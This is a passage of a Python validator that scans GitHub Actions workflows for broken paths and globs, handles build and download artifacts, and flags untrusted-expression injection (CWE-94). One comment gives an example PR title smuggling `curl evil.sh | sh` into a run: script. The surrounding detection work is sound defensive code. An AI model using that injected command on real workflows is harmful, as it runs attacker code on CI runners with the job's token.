# segment) starts catching glob-formatted matrix variables, makefile vars,
# bash arrays, etc. The narrow prefix list catches the documented symptom
# (post-migration .sh references that no longer exist) without false-positives
# on legitimate workflow constructs.
_WORKFLOW_PATH_PREFIXES: tuple[str, ...] = (
    "scripts/",
    "tests/",
    ".github/",
    ".githooks/",
    "git-hooks/",
    "./",
)

# Glob meta-characters in the same shell sense Python's glob module uses.
_WORKFLOW_GLOB_CHARS: frozenset[str] = frozenset({"*", "?", "[", "]"})

# ── RC-WORKFLOW-PATH-BROKEN mid-job build-artifact awareness (issue #117/#116) ─
# A workflow that builds a binary and then runs it references a path that can
# NEVER exist in the repo — e.g. `bash scripts/.../stage.sh ...` produces
# `./dist/foo` and the next step runs `./dist/foo --help`. Flagging that as
# "does not exist on disk" is a FP on the normal shape of every build/release
# workflow. Before flagging a literal path, suppress it when EITHER signal holds
# (both kept narrow so a genuinely-broken canonical-entry-point ref still fires):
#   (a) the path sits under a conventional BUILD-OUTPUT directory; OR
#   (b) an EARLIER step in the SAME job plausibly CREATES it — an earlier run:
#       mentions the same path, or runs a build/compile/stage command.
# Conventional build-output roots (leading "./" tolerated, matched as the first
# path segment so a source dir like "distributions/" is NOT caught).
_WORKFLOW_BUILD_OUTPUT_DIRS: frozenset[str] = frozenset(
    {"dist", "build", "target", "out", "bin", ".bin", "output", "release", "artifacts"}
)
# Build/compile/stage command shapes an earlier step may use to produce a path.
# re2-safe (no lookaround); matched against earlier same-job run: text.
_WORKFLOW_BUILD_CMD_RE = re.compile(
    r"\bcargo\s+build\b"
    r"|\bgo\s+build\b"
    r"|\b(?:npm|pnpm|yarn|bun)\s+run\s+build\b"
    r"|\bmake\b"
    r"|\bcmake\b"
    r"|\bmeson\b"
    r"|\bgradle\b"
    r"|\bdotnet\s+build\b"
    r"|\bstage\b"  # a *stage* step (e.g. scripts/.../stage.sh) produces artifacts
    r"|\bbuild\.sh\b",
    re.IGNORECASE,
)


def _strip_leading_dotslash(token: str) -> str:
    """Drop a single leading ``./`` from a path token (``./dist/x`` → ``dist/x``)."""
    return token[2:] if token.startswith("./") else token


def _is_under_build_output_dir(token: str) -> bool:
    """True iff ``token``'s FIRST path segment is a conventional build-output
    directory (``dist/``, ``build/``, ``target/`` … with a leading ``./``
    tolerated). Matching the leading segment (not a substring) avoids catching
    a legitimate source dir whose name merely starts with one of these words
    (e.g. ``distributions/foo``)."""
    cleaned = _strip_leading_dotslash(token)
    head = cleaned.split("/", 1)[0]
    return bool(head) and head in _WORKFLOW_BUILD_OUTPUT_DIRS


def _collect_jobs_run_text(content: str) -> list[tuple[int, int, str]]:
    """Return one ``(job_start_line, job_end_line, job_run_text)`` triple per
    workflow JOB — the concatenation of every ``run:`` body in that job, used to
    answer "does an earlier step in the same job create this path?".

    Best-effort structural parse via ``yaml.safe_load``. The line span is
    located by re-finding each job's first non-empty ``run:`` body and the next
    job's start. On any parse failure the list is empty, so the caller falls
    back to flagging (FN-safe — a real broken ref is never silently dropped by
    a parse failure)."""
    try:
        doc = yaml.safe_load(content)
    except yaml.YAMLError:
        return []
    if not isinstance(doc, dict):
        return []
    jobs = doc.get("jobs")
    if not isinstance(jobs, dict):
        return []

    results: list[tuple[int, int, str]] = []
    for job in jobs.values():
        if not isinstance(job, dict):
            continue
        steps = job.get("steps")
        run_bodies: list[str] = []
        if isinstance(steps, list):
            for step in steps:
                if isinstance(step, dict) and isinstance(step.get("run"), str):
                    run_bodies.append(step["run"])
        if not run_bodies:
            continue
        # Locate the job's line span: first run body line → last run body's end.
        first_line, _ = _locate_run_body(content, run_bodies[0], 0)
        last_line = first_line
        cursor = 0
        for body in run_bodies:
            ln, cursor = _locate_run_body(content, body, cursor)
            last_line = max(last_line, ln + body.count("\n"))
        results.append((first_line, last_line, "\n".join(run_bodies)))
    return results


def _is_mid_job_build_artifact(
    token: str,
    line_no: int,
    content: str,
    jobs_run_text: list[tuple[int, int, str]],
) -> bool:
    """True iff the literal ``token`` at ``line_no`` is a build artifact that an
    EARLIER step in its SAME job creates — signal (b) of the issue-#116 fix.

    Finds the job whose line span contains ``line_no``, takes that job's raw
    YAML lines UP TO (not including) ``line_no`` (the earlier steps), and
    returns True when that earlier text either mentions the same path token or
    runs a build/compile/stage command. Signal (a) — build-output-dir — is
    checked separately by the caller so it works even without a parseable job
    structure. ``content`` is the raw workflow source; line numbers are
    1-based to match the rest of the validator."""
    cleaned = _strip_leading_dotslash(token)
    src_lines = content.splitlines()
    for job_start, job_end, _job_text in jobs_run_text:
        if not (job_start <= line_no <= job_end):
            continue
        # Earlier-in-job text = raw YAML from the job's first run body line up
        # to (excluding) the offending line. 1-based → 0-based slice; clamp.
        lo = max(0, job_start - 1)
        hi = max(lo, line_no - 1)
        earlier_text = "\n".join(src_lines[lo:hi])
        if cleaned and cleaned in earlier_text:
            return True
        if token in earlier_text:
            return True
        if _WORKFLOW_BUILD_CMD_RE.search(earlier_text):
            return True
        return False
    return False


# ── RC-WORKFLOW-PATH-BROKEN download-artifact awareness (TRDD-V7K2QF8M) ────────
# A path CONSUMED by a run: step but PRODUCED at runtime by an earlier
# actions/download-artifact step can never exist in the repo checkout — the
# action materialises the artifacts under its `with.path:` directory at job
# runtime. Flagging such a path "does not exist on disk" is a FP on the standard
# fan-in shape: a matrix of jobs uploads per-shard reports, then an aggregate job
# downloads them into e.g. `reports-in/` and merges (exactly CPV's own free-CI
# matrix-shard Validate job). Signal (b)'s _collect_jobs_run_text only harvests
# `run:` bodies, so it is BLIND to a download-artifact step (a `uses:` step) — a
# separate structural pass is needed. Kept PER-JOB (artifacts live on one
# runner; a download in job A does not populate job B's checkout) and NARROW
# (only the download-artifact action, only its explicit non-`.` path dir) so a
# genuinely-broken repo reference in the same job still fires.
_DOWNLOAD_ARTIFACT_ACTION: str = "download-artifact"


def _collect_jobs_artifact_dirs(content: str) -> list[tuple[int, int, set[str]]]:
    """Return one ``(job_start_line, job_end_line, artifact_dirs)`` triple per
    workflow JOB that has at least one ``run:`` body, where ``artifact_dirs`` is
    the set of directories that job's ``actions/download-artifact`` steps
    materialise (their explicit ``with.path:`` value; an omitted/`.`/empty path
    is DELIBERATELY not recorded — extraction into the CWD cannot be mapped to a
    known dir, so suppressing on it would risk masking a real broken ref).

    The job line span is computed exactly as in ``_collect_jobs_run_text`` (from
    the job's ``run:`` bodies) — a job with no ``run:`` body can hold no flagged
    token, so it needs no entry. Best-effort structural parse via
    ``yaml.safe_load``; on any parse failure the list is empty and the caller
    falls back to flagging (FN-safe — a real broken ref is never silently
    dropped by a parse failure)."""
    try:
        doc = yaml.safe_load(content)
    except yaml.YAMLError:
        return []
    if not isinstance(doc, dict):
        return []
    jobs = doc.get("jobs")
    if not isinstance(jobs, dict):
        return []

    results: list[tuple[int, int, set[str]]] = []
    for job in jobs.values():
        if not isinstance(job, dict):
            continue
        steps = job.get("steps")
        if not isinstance(steps, list):
            continue
        run_bodies: list[str] = []
        artifact_dirs: set[str] = set()
        for step in steps:
            if not isinstance(step, dict):
                continue
            if isinstance(step.get("run"), str):
                run_bodies.append(step["run"])
            uses = step.get("uses")
            if isinstance(uses, str) and _DOWNLOAD_ARTIFACT_ACTION in uses:
                with_block = step.get("with")
                if isinstance(with_block, dict) and isinstance(with_block.get("path"), str):
                    d = _strip_leading_dotslash(with_block["path"].strip()).rstrip("/")
                    if d and d != ".":
                        artifact_dirs.add(d)
        # No run body → no flaggable token here; no artifact dir → nothing to
        # suppress. Either way this job contributes no suppression span.
        if not run_bodies or not artifact_dirs:
            continue
        first_line, _ = _locate_run_body(content, run_bodies[0], 0)
        last_line = first_line
        cursor = 0
        for body in run_bodies:
            ln, cursor = _locate_run_body(content, body, cursor)
            last_line = max(last_line, ln + body.count("\n"))
        results.append((first_line, last_line, artifact_dirs))
    return results


def _is_downloaded_artifact_path(
    token: str,
    line_no: int,
    jobs_artifact_dirs: list[tuple[int, int, set[str]]],
) -> bool:
    """True iff the literal ``token`` at ``line_no`` resolves UNDER a directory
    that an ``actions/download-artifact`` step in its SAME job materialises at
    runtime — so the path is produced, not a broken repo reference.

    FN-safe: a token outside every download-artifact ``path:`` dir (a genuine
    missing file) is not suppressed, and a matching path in a DIFFERENT job than
    the download step still flags (per-job scoping — artifacts are per-runner)."""
    cleaned = _strip_leading_dotslash(token)
    for job_start, job_end, artifact_dirs in jobs_artifact_dirs:
        if not (job_start <= line_no <= job_end):
            continue
        for d in artifact_dirs:
            if cleaned == d or cleaned.startswith(d + "/"):
                return True
        return False
    return False


# Trailing shell control operators that frequently glue onto path-like
# tokens because shlex.split does NOT consume them as token separators —
# they are shell metacharacters, not whitespace. Without stripping them,
# `for h in scripts/hooks/*.py; do` produces the token
# `scripts/hooks/*.py;` (with the semicolon attached), which globs to
# zero matches and triggers a spurious MAJOR. Symmetric set for leading
# operators (case branches, leading pipes); the sets must remain narrow
# so we don't accidentally strip a leading dot or path separator.
_TRAILING_SHELL_OPS: str = ";)&|<>"
_LEADING_SHELL_OPS: str = "(&|"


def _strip_shell_ops(token: str) -> str:
    """Remove trailing/leading shell control operators (``;``, ``)``,
    ``&``, ``|``, ``<``, ``>``, ``(``) that shlex.split leaves glued onto
    path-like tokens. ``str.rstrip`` / ``lstrip`` take a *set* of
    characters, so this collapses runs of mixed operators in one pass
    (e.g. ``scripts/foo.sh;)`` → ``scripts/foo.sh``).
    """
    return token.lstrip(_LEADING_SHELL_OPS).rstrip(_TRAILING_SHELL_OPS)


def _looks_like_workflow_path(token: str) -> bool:
    """True iff ``token`` is a candidate path argument extracted from a
    workflow ``run:`` body.

    Excludes flag tokens (``-x``), URLs (``http://...``, ``https://...``),
    env-var refs (``${{ matrix.x }}``, ``$FOO``, ``${HOME}``), tokens
    that *contain* a shell variable reference anywhere (``./$h``,
    ``path/${VAR}/x.sh``), bare binaries (``shellcheck``, ``bash``), and
    KEY=VALUE assignments.
    """
    if not token:
        return False
    # Flags: -x, --foo, ---bar (anything starting with `-`).
    if token.startswith("-"):
        return False
    # URLs.
    lowered = token.lower()
    if (
        lowered.startswith("http://")
        or lowered.startswith("https://")
        or lowered.startswith("git+ssh://")
        or lowered.startswith("ssh://")
    ):
        return False
    # Shell variable references and GitHub Actions expressions. ${{ ... }}
    # is the GHA expression form; $FOO and ${FOO} are POSIX shell. We
    # exclude the token when ``$`` appears ANYWHERE in it — not just at
    # the start. shlex.split with posix=True strips the surrounding
    # quotes from `./"$h"`, leaving the bare string `./$h` which would
    # otherwise pass the path-prefix check below and be reported as a
    # missing literal. Any token containing ``$`` is dynamic at runtime
    # and cannot be statically validated against the filesystem, so the
    # honest answer is "not a literal path".
    if "$" in token:
        return False
    # Backticked command substitutions are not paths. ($-anchored
    # substitutions like $(...) are already excluded by the $-anywhere
    # rule above.)
    if token.startswith("`"):
        return False
    # KEY=VALUE shell assignments — the token isn't a path even when the value
    # part *contains* one (the assignment as a whole is a single token).
    if "=" in token and "/" not in token.split("=", 1)[0]:
        return False
    # Issue #36 fix: GitHub Actions workflow-command annotations
    # (``::error::``, ``::warning::``, ``::notice::``, ``::group::``,
    # ``::endgroup::``, ``::add-mask::``, etc.) are not paths. The
    # quoted string after the ``::`` markers can mention a script path
    # by name (e.g. ``::error::This tag was likely pushed without going
    # through scripts/publish.py``) but the whole token is a message
    # body, not a path argument. POSIX paths cannot contain the
    # sequence ``::`` (a colon is legal in a filename, but the literal
    # ``::error::`` shape is unique to GHA annotations).
    if "::" in token:
        return False
    # Real paths do not contain whitespace AFTER shlex.split has run.
    # shlex.split with posix=True collapses any surrounding quotes, so
    # a quoted string like ``"foo bar.sh"`` becomes the single token
    # ``foo bar.sh``. Such tokens look like a path-with-space, but
    # workflow ``run:`` bodies almost always use script-named-without-
    # spaces — and a workflow author quoting a space-containing string
    # is overwhelmingly likely to be passing a message, not a path.
    if any(ws in token for ws in (" ", "\t", "\n")):
        return False
    # Path-shape heuristic — must start with one of the known repo prefixes
    # OR end in a recognised extension. Avoids flagging bare command names
    # like ``shellcheck`` or ``bash``.
    if any(token.startswith(p) for p in _WORKFLOW_PATH_PREFIXES):
        return True
    if token.endswith((".sh", ".py", ".yml", ".yaml", ".toml", ".json")):
        # An unprefixed extension hit ('foo.sh') is too aggressive — only
        # flag when the token also contains a path separator. ``echo done.sh``
        # would otherwise emit a false positive.
        if "/" in token:
            return True
    return False


def _is_workflow_glob(token: str) -> bool:
    """Treat ``token`` as a glob iff it contains shell wildcards. Anything
    else is a literal path. Mirrors Python's ``glob`` module which treats
    ``*``, ``?`` and ``[…]`` as wildcards."""
    return any(ch in _WORKFLOW_GLOB_CHARS for ch in token)


def _scan_workflow_run_body(body: str, body_start_line: int) -> list[tuple[str, int]]:
    """Yield (token, absolute_line_no) tuples for every path-like token
    found in a workflow ``run:`` body.

    The body may be multi-line (``run: |`` literal block scalar). Each
    line is shlex-tokenised independently with ``posix=True`` so quoted
    strings collapse to single tokens. Tokeniser failures (unbalanced
    quotes from ``run: |`` heredoc bodies, half-written EOF blocks, etc.)
    fall back to whitespace-splitting that line — better than skipping
    the entire file.
    """
    results: list[tuple[str, int]] = []
    for offset, line in enumerate(body.splitlines()):
        # Comments and empty lines: nothing to extract.
        stripped = line.lstrip()
        if not stripped or stripped.startswith("#"):
            continue
        try:
            tokens = shlex.split(line, comments=True, posix=True)
        except ValueError:
            tokens = line.split()
        for raw_token in tokens:
            # Strip shell control operators that shlex.split does not treat
            # as token separators (`;`, `)`, `&`, `|`, `<`, `>` trailing;
            # `(`, `&`, `|` leading). Without this step the for-loop
            # syntax `for h in scripts/hooks/*.py; do` produces the token
            # `scripts/hooks/*.py;` — a glob that matches zero files and
            # triggers a spurious MAJOR. The strip is safe: pathnames
            # ending in those characters are not legal in POSIX command
            # arguments without explicit quoting (which shlex would have
            # consumed before we see the token here).
            token = _strip_shell_ops(raw_token)
            if _looks_like_workflow_path(token):
                results.append((token, body_start_line + offset))
    return results


def _collect_run_blocks(content: str) -> list[tuple[str, int]]:
    """Extract every ``run:`` body from a workflow YAML as a (body, line_no)
    list. Falls back to a regex pass when ``yaml.safe_load`` fails — better
    than giving up because of a single malformed step.

    We use a hybrid approach: PyYAML for structural extraction, then
    re-locate the body in the raw source so we can attach correct line
    numbers (PyYAML strips them). The line number returned is the line
    of the first content line of the body, NOT the line of the ``run:``
    key — the user wants citations like ``ci.yml:42`` to point at the
    offending command, not at the block-header line above it.
    """
    blocks: list[tuple[str, int]] = []

    # ── Structural pass via yaml.safe_load ────────────────────────────
    try:
        doc = yaml.safe_load(content)
    except yaml.YAMLError:
        doc = None

    # Monotonic search cursor so repeated identical ``run:`` bodies are each
    # located at their own offset rather than all matching the first occurrence
    # (audit MED #46). PyYAML preserves mapping insertion order, so ``_walk``
    # visits ``run:`` keys in (approximately) source order, which is what makes
    # advancing a single forward-only cursor correct.
    search_cursor = 0

    def _walk(node: Any) -> None:
        nonlocal search_cursor
        if isinstance(node, dict):
            for k, v in node.items():
                if k == "run" and isinstance(v, str):
                    body_start, search_cursor = _locate_run_body(content, v, search_cursor)
                    blocks.append((v, body_start))
                else:
                    _walk(v)
        elif isinstance(node, list):
            for item in node:
                _walk(item)

    if doc is not None:
        _walk(doc)
        if blocks:
            return blocks

    # ── Regex fallback ─────────────────────────────────────────────────
    # When PyYAML can't parse (e.g. tab indentation, unsupported tag), or
    # the document parsed but contained zero ``run:`` keys (some workflows
    # use only ``uses:`` actions), fall back to a regex that finds every
    # ``run:`` line and grabs either the inline value or the literal-block
    # body that follows.
    pattern = re.compile(r"^([ \t]*)run:[ \t]*(\|[+-]?|>[+-]?)?[ \t]*(.*)$", re.MULTILINE)
    for m in pattern.finditer(content):
        indent = m.group(1)
        block_marker = (m.group(2) or "").strip()
        inline_value = m.group(3)
        # Line number of the body's first physical line (NOT the run: line
        # itself — the diagnostic message should point at the offending
        # command). For inline ``run: foo`` that's the same line; for
        # block ``run: |`` it's the next line.
        line_at_run_key = content[: m.start()].count("\n") + 1
        if block_marker.startswith("|") or block_marker.startswith(">"):
            # Block scalar — collect indented continuation lines.
            lines = content.splitlines()
            start_idx = line_at_run_key  # 1-based: line AFTER the run: line
            collected: list[str] = []
            for idx in range(start_idx, len(lines)):
                line = lines[idx]
                if not line.strip():
                    collected.append("")
                    continue
                # Block ends when indentation regresses to or below the
                # ``run:`` line's indentation.
                line_indent = line[: len(line) - len(line.lstrip())]
                if len(line_indent) <= len(indent):
                    break
                collected.append(line)
            body = "\n".join(collected).rstrip("\n")
            blocks.append((body, start_idx + 1))  # 1-based body line
        else:
            blocks.append((inline_value or "", line_at_run_key))

    return blocks


def _locate_run_body(content: str, body: str, search_from: int = 0) -> tuple[int, int]:
    """Best-effort 1-based line number of a ``run:`` body inside the raw
    YAML source. Used when PyYAML stripped the line metadata.

    Strategy: search for the first non-empty line of ``body`` as a substring,
    starting at character offset ``search_from``. Returns ``(line_no, next_pos)``
    where ``next_pos`` is the character offset just past the match — the caller
    passes it back as ``search_from`` for the next body so that two ``run:``
    blocks sharing the same first non-empty line resolve to DISTINCT source
    lines instead of both collapsing onto the first occurrence (audit MED #46).
    Falls back to ``(1, search_from)`` when the body can't be located, leaving
    the cursor unmoved.
    """
    first_line = next((line for line in body.splitlines() if line.strip()), body)
    if not first_line:
        return 1, search_from
    needle = first_line.strip()
    idx = content.find(needle, search_from)
    if idx < 0:
        return 1, search_from
    return content[:idx].count("\n") + 1, idx + len(needle)


def validate_workflow_path_broken(plugin_root: Path, report: ValidationReport) -> None:
    """Detect broken literal paths and zero-match globs in workflow ``run:``
    bodies — issue #21 ask #2 (RC-WORKFLOW-PATH-BROKEN, MAJOR).

    Symptom this rule catches: a cpv-canonical-pipeline migration that
    consolidates several scripts/*.sh helpers into publish.py but leaves
    the workflow YAML still invoking the old shellcheck-on-globs lines:

        run: shellcheck scripts/dispatch.sh scripts/detectors/*.sh \\
                        scripts/hooks/*.sh scripts/lib/*.sh .githooks/pre-push

    After consolidation, ``scripts/detectors/`` no longer exists, so
    ``scripts/detectors/*.sh`` matches zero files and the workflow
    silently passes (shellcheck reports zero issues on zero files). The
    plugin then ships with NO shellcheck coverage, even though CI says
    "green."

    This validator detects the symptom by:
      1. Walking every ``.github/workflows/*.yml``/``*.yaml`` file.
      2. Extracting every ``run:`` body (multi-line block scalars too).
      3. shlex-tokenising each line and selecting "path-like" tokens
         via ``_looks_like_workflow_path``.
      4. For literals: ``(plugin_root / token).exists()`` → MAJOR if
         missing.
      5. For globs (token contains ``*``/``?``/``[``): ``glob.glob`` from
         the plugin root → MAJOR if zero matches.

    Severity is MAJOR (not CRITICAL): the workflow still runs, but the
    intended check is silently no-op'd. MAJOR means publish.py blocks the
    release until the dangling reference is fixed. Severity NOT CRITICAL
    because there is no security loss — only a lost lint/test signal.

    Skipped when:
      - The plugin has no ``.github/workflows/`` directory.
      - The token is a flag (``-x``), URL, env-var ref, or KEY=VALUE
        assignment (handled by ``_looks_like_workflow_path``).
    """
    workflows_dir = plugin_root / ".github" / "workflows"
    if not workflows_dir.is_dir():
        return

    yaml_files: list[Path] = sorted(workflows_dir.glob("*.yml")) + sorted(workflows_dir.glob("*.yaml"))
    if not yaml_files:
        return

    plugin_root_str = str(plugin_root)
    found_any = False

    for yaml_path in yaml_files:
        try:
            content = yaml_path.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        rel_path = str(yaml_path.relative_to(plugin_root))

        # Issue #116: per-job run-text spans, so a literal path that an earlier
        # step in the SAME job builds (e.g. `./dist/foo` after a stage/build
        # step) is recognised as a build artifact rather than flagged as
        # missing. Computed once per file.
        jobs_run_text = _collect_jobs_run_text(content)

        # TRDD-V7K2QF8M: a path materialised at runtime by an actions/download-
        # artifact step (under its with.path: dir) is not a repo file — collect
        # those per-job dirs once so the token loop can skip them. Signal (b)'s
        # run-text pass is blind to a `uses:` download step, so this is separate.
        jobs_artifact_dirs = _collect_jobs_artifact_dirs(content)

        run_blocks = _collect_run_blocks(content)
        for body, body_start_line in run_blocks:
            for token, line_no in _scan_workflow_run_body(body, body_start_line):
                # A runtime-downloaded artifact path is produced on the runner,
                # never present in the repo checkout — do not flag it. FN-safe:
                # a token outside every download-artifact path: dir (a genuine
                # missing file) falls through and is still validated below.
                if _is_downloaded_artifact_path(token, line_no, jobs_artifact_dirs):
                    continue
                if _is_workflow_glob(token):
                    # Resolve the glob from the plugin root. Use
                    # ``recursive=False`` so ``*`` does NOT cross directory
                    # boundaries (matches shell glob semantics, which is
                    # what the workflow author wrote). ``**/*.sh`` would
                    # need recursive=True, but the heuristic above only
                    # accepts tokens with ``*`` not ``**``-style — and
                    # even if it did, shell globs default non-recursive
                    # unless the user enables ``shopt -s globstar``.
                    abs_pattern = str(Path(plugin_root_str) / token)
                    matches = _glob.glob(abs_pattern)
                    if not matches:
                        found_any = True
                        report.major(
                            f"[RC-WORKFLOW-PATH-BROKEN] {rel_path}:{line_no} — "
                            f"glob '{token}' matches zero files in the plugin tree. "
                            "If a cpv-canonical-pipeline migration consolidated the "
                            "matched files into publish.py, remove the dangling "
                            "glob from the workflow body; otherwise restore the "
                            "missing files.",
                            file=rel_path,
                            line=line_no,
                        )
                else:
                    target = plugin_root / token
                    if not target.exists():
                        # Issue #116: a mid-job build artifact can never exist in
                        # the repo. Suppress when the path is under a build-output
                        # directory (signal a) OR an earlier same-job step builds
                        # it (signal b). FN-safe: a broken ref to a real canonical
                        # entry-point (NOT under a build dir, NOT created earlier)
                        # still flags — e.g. `python scripts/removed-real-file.py`.
                        if _is_under_build_output_dir(token) or _is_mid_job_build_artifact(
                            token, line_no, content, jobs_run_text
                        ):
                            continue
                        found_any = True
                        report.major(
                            f"[RC-WORKFLOW-PATH-BROKEN] {rel_path}:{line_no} — "
                            f"literal path '{token}' does not exist on disk. "
                            "Update the workflow to point at the new canonical "
                            "entry-point (e.g. publish.py / cpv_lint_engine), or "
                            "restore the missing file.",
                            file=rel_path,
                            line=line_no,
                        )

    if not found_any and yaml_files:
        report.passed(
            f"All workflow run: paths/globs resolve in {len(yaml_files)} workflow file(s) (RC-WORKFLOW-PATH-BROKEN)"
        )


# =============================================================================
# GitHub-Actions expression injection (RC-WORKFLOW-EXPR-INJECT, MAJOR, CWE-94)
# =============================================================================
# `${{ ... }}` is substituted by the runner as TEXT, BEFORE the shell (or the
# github-script JS engine) ever parses the body. So an attacker-controlled
# value spliced straight into a `run:` script is not an argument — it is source
# code: a PR titled ``a"; curl evil.sh | sh; #`` executes on the runner with the
# job's token. The documented fix is to bind the expression to an `env:` var and
# reference it as a quoted shell variable (`"$PR_TITLE"`), which the shell reads
# as data, never as code.
#
# The rule fires ONLY for an explicit UNTRUSTED-context allowlist (GitHub's own
# "untrusted input" list), so the safe shapes never fire:
#   * the same expression bound in `env:` and used as `"$VAR"` — an `env:` value
#     is not a run body, so it is never scanned here;
#   * static contexts (`matrix.*`, `runner.*`, `github.workflow`, `secrets.*`,
#     `vars.*`, `env.*`, `job.*`) — not in the untrusted set;
#   * expressions in non-shell keys (`if:`, `name:`, `with:`) — not a run body.
# re2-safe: no lookaround, bounded quantifiers only.
_GHA_EXPR_RE = re.compile(r"\$\{\{(?P<expr>.{0,500}?)\}\}", re.DOTALL)

_GHA_UNTRUSTED_CONTEXT_RE = re.compile(
    # Leading boundary instead of a lookbehind (re2 has none): the context must
    # start a token, so `mygithub.event.x` / `x.inputs.y` do not match.
    r"(?:^|[^A-Za-z0-9_.])"
    r"(?P<ctx>"
    r"github\.event\.[A-Za-z0-9_.]{1,200}"
    r"|github\.head_ref"
    r"|inputs\.[A-Za-z0-9_-]{1,100}"
    r"|steps\.[A-Za-z0-9_-]{1,100}\.outputs\.[A-Za-z0-9_-]{1,100}"
    r"|needs\.[A-Za-z0-9_-]{1,100}\.outputs\.[A-Za-z0-9_-]{1,100}"
    r")"
)


def _scan_shell_context_expr_injection(body: str, body_start_line: int) -> list[tuple[str, int]]:
    """Return ``(untrusted_context, absolute_line_no)`` for every untrusted
    ``${{ ... }}`` expression interpolated inside a shell-context body.

    ``body`` is a ``run:`` script or an ``actions/github-script`` ``script:``
    program; both are interpolated as TEXT before execution, so the same rule
    applies to each.
    """
    hits: list[tuple[str, int]] = []
    for expr_match in _GHA_EXPR_RE.finditer(body):
        expr = expr_match.group("expr")
        ctx_match = _GHA_UNTRUSTED_CONTEXT_RE.search(expr)
        if ctx_match is None:
            continue
        line_no = body_start_line + body[: expr_match.start()].count("\n")
        hits.append((ctx_match.group("ctx"), line_no))
    return hits


def _collect_github_script_blocks(content: str) -> list[tuple[str, int]]:
    """Extract every ``actions/github-script`` ``with.script:`` body as a
    ``(body, line_no)`` list.

    Structural (PyYAML) only: unlike ``run:``, a ``script:`` body is a shell
    context ONLY when its step's ``uses:`` names ``actions/github-script``, and
    that association cannot be recovered from a flat regex pass. An unparseable
    workflow yields no github-script blocks (its ``run:`` bodies are still
    covered by ``_collect_run_blocks``'s regex fallback).
    """
    blocks: list[tuple[str, int]] = []
    try:
        doc = yaml.safe_load(content)
    except yaml.YAMLError:
        return blocks
    if doc is None:
        return blocks

    search_cursor = 0

    def _walk(node: Any) -> None:
        nonlocal search_cursor
        if isinstance(node, dict):
            uses = node.get("uses")
            with_block = node.get("with")
            if (
                isinstance(uses, str)
                and "actions/github-script" in uses
                and isinstance(with_block, dict)
                and isinstance(with_block.get("script"), str)
            ):
                script = with_block["script"]
                body_start, search_cursor = _locate_run_body(content, script, search_cursor)
                blocks.append((script, body_start))
            for value in node.values():
                _walk(value)
        elif isinstance(node, list):
            for item in node:
                _walk(item)

    _walk(doc)
    return blocks


def validate_workflow_expression_injection(plugin_root: Path, report: ValidationReport) -> None:
    """Detect GitHub-Actions expression injection (RC-WORKFLOW-EXPR-INJECT, MAJOR).

    Flags an UNTRUSTED-context ``${{ ... }}`` expression interpolated directly
    into a shell context of a workflow — a ``run:`` script or an
    ``actions/github-script`` ``script:`` program. The runner substitutes the
    expression as raw text before the interpreter parses the body, so an
    attacker-controlled value (a PR title, a branch name, a dispatch input, a
    step output derived from any of those) becomes executable code (CWE-94).

    MAJOR, matching the sibling command-injection-class workflow rules
    (``RC-WORKFLOW-PATH-BROKEN``, the inline-Python quoting rule) — it blocks
    ``--strict`` so the publish gate refuses to ship an injectable pipeline.

    Two-sided by construction: the ``env:``-mediated fix, static contexts
    (``matrix.*``/``runner.*``/``secrets.*``/``github.workflow``) and
    expressions in non-shell keys (``if:``/``name:``/``with:``) are never
    scanned or never match, so a hardened workflow produces ZERO findings.
    """
    workflows_dir = plugin_root / ".github" / "workflows"
    if not workflows_dir.is_dir():
        return

    yaml_files = sorted(workflows_dir.glob("*.yml")) + sorted(workflows_dir.glob("*.yaml"))
    if not yaml_files:
        return

    found_any = False
    for yaml_path in yaml_files:
        try:
            content = yaml_path.read_text(encoding="utf-8")
        except (OSError, UnicodeDecodeError):
            continue
        rel_path = str(yaml_path.relative_to(plugin_root))

        blocks = [(body, line, "run:") for body, line in _collect_run_blocks(content)]
        blocks += [(body, line, "github-script script:") for body, line in _collect_github_script_blocks(content)]

        for body, body_start_line, kind in blocks:
            for context, line_no in _scan_shell_context_expr_injection(body, body_start_line):
                found_any = True
                report.major(
                    f"[RC-WORKFLOW-EXPR-INJECT] {rel_path}:{line_no} — untrusted "
                    f"expression `${{{{ {context} }}}}` is interpolated directly into a "
                    f"{kind} body. The runner substitutes it as text before the "
                    "interpreter parses the script, so a crafted value executes as code "
                    "(CWE-94). Bind it in the step's `env:` block and reference the "
                    'quoted shell variable instead (e.g. `env: TITLE: ${{ ... }}` + `"$TITLE"`).',
                    file=rel_path,
                    line=line_no,
                )

    if not found_any:
        report.passed(
            f"No GitHub-Actions expression injection in {len(yaml_files)} workflow file(s) (RC-WORKFLOW-EXPR-INJECT)"
        )


def check_untested_until_release(plugin_root: Path, report: ValidationReport) -> None:
    """Advisory WARNING (NON-BLOCKING): flag a workflow that builds/stages a
    COMPILED BINARY artifact reachable ONLY from tag/release triggers, with NO
    sibling CI push-triggered smoke job exercising the same build/stage
    (RC-UNTESTED-UNTIL-RELEASE, #115 part-5).

    Symptom this catches: a tag-only staging step (e.g. ``cargo build`` then a
    ``stage.sh`` that copies ``target/release/<bin>`` into the release-upload
    dir) that passes actionlint+zizmor+CPV statically but is NEVER exercised by
    a normal push/PR — so a broken path (wrong ``target/`` dir, missing flag)
    is invisible until a tag is cut and fails on every platform at release. The
    fix is a CI smoke job that runs the SAME build+stage on push.

    PRECISION (the make-or-break): the standard canonical ``release.yml`` is
    ALSO tag-triggered and ALSO runs ``gh release upload … SHA256SUMS``, but it
    only stages plain TEXT reports — it has NO compiled-artifact build/stage
    step, so it produces ZERO findings here (verified against the real
    ``gen_release_yml`` output). The discriminator is the binary build/stage,
    delegated to ``cpv_pipeline_profile.workflow_has_compiled_artifact_build``.

    Severity is WARNING — visible but NON-BLOCKING. It NEVER changes the
    VALID/INVALID verdict and NEVER blocks ``--strict`` (advisory only).

    Best-effort + side-effect-free: any error in the underlying detection is
    swallowed by the helper (returns ``[]``), so this never crashes the run.
    """
    # Local import (mirrors the other cpv_pipeline_profile call sites in this
    # module — the helper is regex-only, no PyYAML dependency, all best-effort).
    from cpv_pipeline_profile import untested_until_release_workflows

    offenders = untested_until_release_workflows(plugin_root)
    for wf in offenders:
        try:
            rel_path = str(wf.relative_to(plugin_root))
        except ValueError:
            rel_path = wf.name
        report.warning(
            f"[RC-UNTESTED-UNTIL-RELEASE] {rel_path} — builds/stages compiled "
            "artifacts but runs only on tag/release triggers; no push/PR-triggered "
            "smoke job exercises the build/stage, so a broken step is invisible "
            "until a tag is cut (the janitor v0.7.0 staging incident). Add a CI "
            "smoke job that runs the same build+stage on push (build ONE target, "
            "run the same stage script, execute the staged binary). Advisory only "
